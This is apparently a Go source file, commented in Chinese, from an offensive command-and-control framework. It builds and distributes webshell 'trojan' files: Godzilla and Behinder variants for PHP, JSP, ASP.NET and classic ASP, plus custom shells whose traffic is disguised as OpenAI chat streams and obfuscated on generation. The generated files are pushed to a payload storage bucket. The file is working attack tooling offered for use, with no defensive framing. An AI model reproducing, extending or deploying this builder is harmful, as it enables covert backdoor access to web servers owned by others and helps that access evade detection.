package bridge

// Builder（builder-menu/v1）：让 master 的「生成载荷」页对着本节点出马文件。
//
// 这一块在别处是「编译 + 推产物」，在 webshell 节点是「模板拼装 + 推产物」：
// 14 个加密器 / 7 种马文件全部由 engines/godzilla/gen 现成生成，剩下一半工作是
// 按规范把产物经 push_grants 的一次性凭据推到文件节点 trojan 桶。
//
// 与 master 的契约（sdk/spec/listener-builder.md）：
//   - 五段菜单顺序固定、help 非空、禁用项给原因；
//   - GeneratePayload 二次校验 os/arch/payload/compile_options；
//   - 产物只经数据面推（监听器不持有文件节点 access_key）；
//   - 响应只回 ok/message/payload/filename/object_key/size/sha256，凭据与地址不回显。

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"regexp"
	"strings"

	"xuantong/sdk/beaconsdk"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"

	bhcodec "xuantong/webshelllistener/engines/behinder/codec"
	bhgen "xuantong/webshelllistener/engines/behinder/gen"
	"xuantong/webshelllistener/engines/godzilla/gen"
	xt "xuantong/webshelllistener/engines/xt"
	xtgen "xuantong/webshelllistener/engines/xt/gen"
)

// builderPayload 是「载荷生成」段的一个选项。
type builderPayload struct {
	Value string
	Label string
	Help  string
}

// builderPayloads 是全量可生成的马文件（哥斯拉 14 个加密器 + 冰蝎 6 种马 + 玄同 4 种）。
//
// 两类马的参数要求不同，所以前端只给一个「特殊参数」输入框，由这里的
// parseSpecialParams 按载荷类型决定「必须给 key」还是「只给 pass」。
var builderPayloads = []builderPayload{
	{"php_xor_base64", "PHP · XOR_BASE64 · shell.php", "哥斯拉原生 PHP 马，密码 + 密钥，BASE64 传输"},
	{"php_xor_raw", "PHP · XOR_RAW · raw.php", "PHP 原始字节传输（读 php://input），不 base64"},
	{"php_eval_eval", "PHP · EVAL_XOR_BASE64 · eval.php", "一行 eval 入口马，shell 随请求带过去"},
	{"java_aes_base64", "Java · AES_BASE64 · shell.jsp", "JSP 马，AES + BASE64，支持 .jspx（编译选项）"},
	{"java_aes_raw", "Java · AES_RAW · raw.jsp", "JSP 马原始字节传输"},
	{"csharp_aes_base64", "C# · AES_BASE64 · shell.aspx", "ASP.NET 马，支持 .ashx（编译选项）"},
	{"csharp_aes_raw", "C# · AES_RAW · raw.aspx", "ASP.NET 原始字节传输（不能声明表单类型）"},
	{"csharp_asmx_aes_base64", "C# · ASMX_AES_BASE64 · shell.asmx", "SOAP 信封；口令必须是合法 C# 标识符"},
	{"csharp_eval_eval", "C# · EVAL_AES_BASE64 · eval.aspx", "JScript 一行 eval 入口页"},
	{"asp_base64", "ASP · BASE64 · shell.asp", "经典 ASP（IIS），BASE64"},
	{"asp_xor_base64", "ASP · XOR_BASE64 · xor.asp", "经典 ASP，XOR + BASE64"},
	{"asp_raw", "ASP · RAW · raw.asp", "经典 ASP，完全明文（靠 Content-Type 识别）"},
	{"asp_xor_raw", "ASP · XOR_RAW · xor_raw.asp", "经典 ASP，XOR 但不 base64"},
	{"asp_eval_eval", "ASP · EVAL_BASE64 · eval.asp", "经典 ASP，一行 eval 入口马"},

	{"behinder_php", "冰蝎 · PHP · shell.php", "冰蝎 PHP 马（AES-128-CBC + base64），只要口令"},
	{"behinder_jsp", "冰蝎 · JSP · shell.jsp", "冰蝎 JSP 马（AES-128-ECB），只要口令"},
	{"behinder_jspx", "冰蝎 · JSPX · shell.jspx", "冰蝎 JSP 马的 XML 语法变体"},
	{"behinder_aspx", "冰蝎 · ASPX · shell.aspx", "冰蝎 ASP.NET 马（AES-128-CBC），只要口令"},
	{"behinder_ashx", "冰蝎 · ASHX · shell.ashx", "冰蝎 ASP.NET 一般处理程序变体"},
	{"behinder_asp", "冰蝎 · ASP · shell.asp", "冰蝎经典 ASP 马（XOR），只要口令"},

	{"xt_php", "Xuantong · PHP · chat.php", "xuantong_webshell PHP 马：流量伪装成 OpenAI 流式对话（16 位密钥，生成即随机混淆）"},
	{"xt_jsp", "Xuantong · JSP · chat.jsp", "xuantong_webshell JSP 马，支持 .jspx（编译选项），生成即随机混淆"},
	{"xt_aspx", "Xuantong · ASPX · chat.aspx", "xuantong_webshell ASP.NET 马，支持 .ashx（编译选项），生成即随机混淆"},
	{"xt_asp", "Xuantong · ASP · chat.asp", "xuantong_webshell 经典 ASP 马（IIS），生成即随机混淆"},
}

var (
	paramPassRe  = regexp.MustCompile(`^[A-Za-z0-9_@!#%.\-+]{1,64}$`)
	paramKeyRe   = regexp.MustCompile(`^[A-Za-z0-9_@!#%.\-+]{8,64}$`)
	identifierRe = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]{0,63}$`)
)

// GetBuilderMenu 返回五段式菜单。
func (n *Node) GetBuilderMenu(ctx context.Context, req *pb.BuilderMenuReq) (*pb.BuilderMenuRsp, error) {
	osName, arch := normalizeTarget(req.GetOs(), req.GetArch())

	payloadOpts := make([]*pb.BuilderOption, 0, len(builderPayloads))
	for _, p := range builderPayloads {
		payloadOpts = append(payloadOpts, &pb.BuilderOption{
			Value: p.Value, Label: p.Label, Help: p.Help, Enabled: true,
			DefaultSelected: p.Value == "php_xor_base64",
		})
	}

	menu := &pb.BuilderMenu{
		MenuVersion: workersdk.BuilderMenuVersion,
		Os:          osName,
		Arch:        arch,
		Available:   true,
		TargetOs: &pb.BuilderSection{
			Help:    "马跑在目标站点的解释器里：PHP/Java 多为 Linux，ASP/.NET 多为 Windows。此项只影响产物标注，不改变加密器。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: "windows", Label: "Windows", Help: "IIS / ASP.NET / 经典 ASP / Windows 上的 PHP", Enabled: true, DefaultSelected: osName == "windows"},
				{Value: "linux", Label: "Linux", Help: "Apache/Nginx + PHP / Tomcat + JSP", Enabled: true, DefaultSelected: osName == "linux"},
			},
		},
		TargetArch: &pb.BuilderSection{
			Help:    "webshell 是脚本，不区分架构；此处仅用于产物标注与台账记录。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: "x64", Label: "x64 / amd64", Help: "64 位目标（标注用）", Enabled: true, DefaultSelected: arch == "x64"},
				{Value: "x86", Label: "x86", Help: "32 位目标（标注用）", Enabled: true, DefaultSelected: arch == "x86"},
			},
		},
		CompileOptions: &pb.BuilderSection{
			Help:    "可选变体：只对对应语言生效，其他语言忽略。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: "jspx", Label: "Java 用 .jspx 后缀", Help: "把 JSP 外壳的 < > 转义成 &lt; &gt;，适配 XML 语法的 JSPX 容器", Enabled: true},
				{Value: "ashx", Label: "C# 用 .ashx 后缀", Help: "ASP.NET 一般处理程序外壳（无页面指令）", Enabled: true},
			},
		},
		PayloadGeneration: &pb.BuilderSection{
			Help:    "选择语言与加密器；同一条马只对应一个加密器，接回本节点时按此填写。",
			Enabled: true,
			Options: payloadOpts,
		},
		SpecialParams: &pb.BuilderSection{
			Help:        "格式 pass=<口令>,key=<密钥>。哥斯拉要 pass+key（密钥 8-64 位，派生 key=md5(密钥)[:16]）；冰蝎只要 pass；xuantong_webshell 只填 key=<16 位>（同时派生伪装对话的 API Key）；ASMX 口令必须是合法 C# 标识符。",
			Enabled:     true,
			Placeholder: "pass=pass,key=CHANGE_ME_KEY",
			MaxLength:   256,
		},
	}
	if err := workersdk.ValidateBuilderMenu(menu); err != nil {
		return &pb.BuilderMenuRsp{Ok: false, Message: "菜单构造有误：" + err.Error()}, nil
	}
	return &pb.BuilderMenuRsp{Ok: true, Message: "获取成功！", Menu: menu}, nil
}

// GeneratePayload 生成马文件并推到文件节点 trojan 桶。
func (n *Node) GeneratePayload(ctx context.Context, req *pb.GeneratePayloadReq) (*pb.GeneratePayloadRsp, error) {
	osName, arch := normalizeTarget(req.GetOs(), req.GetArch())

	// ① 二次校验：前端的 enabled 状态不可信，按菜单重新求值。
	payload, ok := findPayload(req.GetPayload())
	if !ok {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "不支持的载荷类型：" + req.GetPayload()}, nil
	}
	opts := map[string]bool{}
	for _, v := range req.GetCompileOptions() {
		switch v {
		case "jspx", "ashx":
			opts[v] = true
		default:
			return &pb.GeneratePayloadRsp{Ok: false, Message: "未知的编译选项：" + v}, nil
		}
	}
	// 特殊参数按载荷家族解析：哥斯拉 pass+key、冰蝎只有 pass、xuantong_webshell 只有 key16。
	var pass, secret string
	var err error
	isBH := strings.HasPrefix(payload.Value, "behinder_")
	isXt := strings.HasPrefix(payload.Value, "xt_")
	if isXt {
		secret, err = parseXtKey(req.GetSpecialParams())
	} else {
		pass, secret, err = parseSpecialParams(req.GetSpecialParams(), !isBH)
		if isBH {
			// 冰蝎只有口令：密钥 = md5(口令)[:16]，由引擎自己派生
			secret = ""
		}
	}
	if err != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: err.Error()}, nil
	}
	if strings.Contains(payload.Value, "asmx") && !identifierRe.MatchString(pass) {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "ASMX 的 WebMethod 名就是口令，必须是合法 C# 标识符（如 pass123）"}, nil
	}

	// ② 生成
	data, filename, codecName := buildShell(payload.Value, pass, secret, opts)
	if len(data) == 0 {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "模板生成失败（载荷为空）"}, nil
	}

	// ③ 推送：只经 push_grants 的一次性凭据写文件节点数据面
	grants := req.GetPushGrants()
	if grants.GetBeaconAddr() == "" || grants.GetTrojanCredential() == "" {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "master 未下发产物推送凭据，无法落产物"}, nil
	}
	route, rerr := n.routeFor(grants.GetBeaconAddr(), RoutePushHTTP, "")
	if rerr != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: rerr.Error()}, nil
	}
	salt := randomHex(8)
	cli := beaconsdk.NewFSClient(grants.GetBeaconAddr(), route)
	defer cli.Close()
	if herr := cli.Handshake(grants.GetTrojanCredential(), beaconsdk.FSOpPush); herr != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "文件节点握手失败：" + herr.Error()}, nil
	}
	key, perr := cli.PushObject(bytes.NewReader(data), int64(len(data)), filename,
		firstNonEmpty(req.GetOperator(), "unknown")+"|"+arch+"|"+salt)
	if perr != nil {
		return &pb.GeneratePayloadRsp{Ok: false, Message: "产物推送失败：" + perr.Error()}, nil
	}

	sum := sha256.Sum256(data)
	return &pb.GeneratePayloadRsp{
		Ok:        true,
		Payload:   codecName,
		Filename:  filename,
		ObjectKey: key,
		Size:      formatFileSize(int64(len(data))),
		SizeBytes: int64(len(data)),
		Sha256:    hex.EncodeToString(sum[:]),
		Message:   "生成成功：" + filename + "（" + osName + "/" + arch + "，口令 " + pass + "）",
	}, nil
}

// normalizeTarget 归一目标系统/架构：未知值回落到节点默认（windows/x64）。
func normalizeTarget(osName, arch string) (string, string) {
	switch strings.ToLower(strings.TrimSpace(osName)) {
	case "linux":
		osName = "linux"
	case "windows":
		osName = "windows"
	default:
		osName = "windows"
	}
	switch strings.ToLower(strings.TrimSpace(arch)) {
	case "x86", "386", "i386", "x32":
		arch = "x86"
	case "x64", "amd64", "x86_64":
		arch = "x64"
	default:
		arch = "x64"
	}
	return osName, arch
}

func findPayload(value string) (builderPayload, bool) {
	for _, p := range builderPayloads {
		if p.Value == value {
			return p, true
		}
	}
	return builderPayload{}, false
}

// parseSpecialParams 解析 `pass=xxx,key=yyy`（也接受 & 或 ; 分隔；单值视为口令）。
//
// needKey=false 用于冰蝎：冰蝎的密钥由口令派生，调用方不需要给 key。
func parseSpecialParams(s string, needKey bool) (pass, key string, err error) {
	s = strings.TrimSpace(s)
	if s == "" {
		if needKey {
			return "", "", fmt.Errorf("请在特殊参数里填写 pass=<口令>,key=<密钥>（密钥至少 8 位）")
		}
		return "", "", fmt.Errorf("请在特殊参数里填写 pass=<口令>")
	}
	for _, part := range strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == '&' || r == ';' }) {
		if part == "" {
			continue
		}
		k, v, has := strings.Cut(part, "=")
		if !has {
			if pass == "" {
				pass = part
				continue
			}
			return "", "", fmt.Errorf("特殊参数格式有误：%q（应为 pass=…,key=…）", part)
		}
		switch strings.ToLower(strings.TrimSpace(k)) {
		case "pass", "pwd", "password":
			pass = v
		case "key", "secret", "secretkey":
			key = v
		default:
			return "", "", fmt.Errorf("未知的特殊参数：%s", k)
		}
	}
	if pass == "" {
		return "", "", fmt.Errorf("特殊参数缺少口令（pass=…）")
	}
	if !paramPassRe.MatchString(pass) {
		return "", "", fmt.Errorf("口令只允许字母、数字与 _@!#%%.-+，长度 1-64（含引号/竖线/空格会破坏马文件）")
	}
	if needKey {
		if key == "" {
			return "", "", fmt.Errorf("特殊参数缺少密钥（key=…，至少 8 位）")
		}
		if !paramKeyRe.MatchString(key) {
			return "", "", fmt.Errorf("密钥只允许字母、数字与 _@!#%%.-+，长度 8-64")
		}
	}
	return pass, key, nil
}

// parseXtKey 解析 xuantong_webshell 的特殊参数：只认 key=<16 位>（也接受裸 16 位）。
func parseXtKey(s string) (string, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return "", fmt.Errorf("xuantong_webshell 请在特殊参数里填写 key=<16 位密钥>（同时派生伪装对话的 API Key）")
	}
	var key string
	for _, part := range strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == '&' || r == ';' }) {
		if part == "" {
			continue
		}
		k, v, has := strings.Cut(part, "=")
		if !has {
			if key == "" {
				key = part
				continue
			}
			return "", fmt.Errorf("特殊参数格式有误：%q（应为 key=<16 位>）", part)
		}
		switch strings.ToLower(strings.TrimSpace(k)) {
		case "key", "secret", "secretkey":
			key = v
		case "pass", "pwd", "password":
			return "", fmt.Errorf("xuantong_webshell 不需要口令，只填 key=<16 位密钥>")
		default:
			return "", fmt.Errorf("未知的特殊参数：%s", k)
		}
	}
	if key == "" {
		return "", fmt.Errorf("特殊参数缺少密钥（key=<16 位>）")
	}
	if err := xt.ValidateKey(key); err != nil {
		return "", err
	}
	return key, nil
}

// buildShell 按载荷键生成字节流，返回 (内容, 文件名, 加密器注册名)。
func buildShell(value, pass, key string, opts map[string]bool) (data []byte, filename, codec string) {
	switch value {
	case "php_xor_base64":
		return gen.PHPShell(pass, key), "shell.php", "PHP_XOR_BASE64"
	case "php_xor_raw":
		return gen.PHPShellRaw(pass, key), "raw.php", "PHP_XOR_RAW"
	case "php_eval_eval":
		return gen.PHPShellEval(pass), "eval.php", "PHP_EVAL_XOR_BASE64"

	case "java_aes_base64":
		if opts["jspx"] {
			return gen.JSPShell(pass, key, true), "shell.jspx", "JAVA_AES_BASE64"
		}
		return gen.JSPShell(pass, key, false), "shell.jsp", "JAVA_AES_BASE64"
	case "java_aes_raw":
		if opts["jspx"] {
			return gen.JSPShellRaw(pass, key, true), "raw.jspx", "JAVA_AES_RAW"
		}
		return gen.JSPShellRaw(pass, key, false), "raw.jsp", "JAVA_AES_RAW"

	case "csharp_aes_base64":
		if opts["ashx"] {
			return gen.CSharpShell(pass, key, "ashx", false), "shell.ashx", "CSHAP_AES_BASE64"
		}
		return gen.CSharpShell(pass, key, "aspx", false), "shell.aspx", "CSHAP_AES_BASE64"
	case "csharp_aes_raw":
		if opts["ashx"] {
			return gen.CSharpShell(pass, key, "ashx", true), "raw.ashx", "CSHAP_AES_RAW"
		}
		return gen.CSharpShell(pass, key, "aspx", true), "raw.aspx", "CSHAP_AES_RAW"
	case "csharp_asmx_aes_base64":
		return gen.CSharpShell(pass, key, "asmx", false), "shell.asmx", "CSHAP_ASMX_AES_BASE64"
	case "csharp_eval_eval":
		return gen.CSharpEvalShell(pass), "eval.aspx", "CSHAP_EVAL_AES_BASE64"

	case "asp_base64":
		return gen.ASPShell(pass, key, "AspBase64"), "shell.asp", "ASP_BASE64"
	case "asp_xor_base64":
		return gen.ASPShell(pass, key, "AspXorBae64"), "xor.asp", "ASP_XOR_BASE64"
	case "asp_raw":
		return gen.ASPShell(pass, key, "AspRaw"), "raw.asp", "ASP_RAW"
	case "asp_xor_raw":
		return gen.ASPShell(pass, key, "AspXorRaw"), "xor_raw.asp", "ASP_XOR_RAW"
	case "asp_eval_eval":
		return gen.ASPShell(pass, key, "AspEvalBase64"), "eval.asp", "ASP_EVAL_BASE64"

	// ---- 冰蝎：只要口令，密钥 = md5(口令)[:16] ----
	case "behinder_php":
		return behinderShell(bhcodec.LangPHP, pass, ""), "shell.php", "behinder:php"
	case "behinder_jsp":
		return behinderShell(bhcodec.LangJSP, pass, ""), "shell.jsp", "behinder:jsp"
	case "behinder_jspx":
		return behinderShell(bhcodec.LangJSP, pass, "jspx"), "shell.jspx", "behinder:jsp"
	case "behinder_aspx":
		return behinderShell(bhcodec.LangASPX, pass, ""), "shell.aspx", "behinder:aspx"
	case "behinder_ashx":
		return behinderShell(bhcodec.LangASPX, pass, "ashx"), "shell.ashx", "behinder:aspx"
	case "behinder_asp":
		return behinderShell(bhcodec.LangASP, pass, ""), "shell.asp", "behinder:asp"

	// ---- xuantong_webshell：只有 16 位线协议密钥（同时派生伪装用的 API Key）----
	case "xt_php":
		return xtShell("php", key, "")
	case "xt_jsp":
		if opts["jspx"] {
			return xtShell("jsp", key, "jspx")
		}
		return xtShell("jsp", key, "")
	case "xt_aspx":
		if opts["ashx"] {
			return xtShell("aspx", key, "ashx")
		}
		return xtShell("aspx", key, "")
	case "xt_asp":
		return xtShell("asp", key, "")
	}
	return nil, "", ""
}

// xtShell 生成 xuantong_webshell 马文件。
func xtShell(lang, key, variant string) ([]byte, string, string) {
	sh, err := xtgen.Generate(lang, key, variant)
	if err != nil {
		return nil, "", ""
	}
	return sh.Data, sh.Filename, sh.Codec
}

// behinderShell 生成冰蝎马文件（口令决定密钥）。
func behinderShell(lang bhcodec.Lang, pass, variant string) []byte {
	sh, err := bhgen.Generate(lang, pass, variant)
	if err != nil {
		return nil
	}
	return sh.Data
}

func randomHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return "00000000"
	}
	return hex.EncodeToString(b)
}
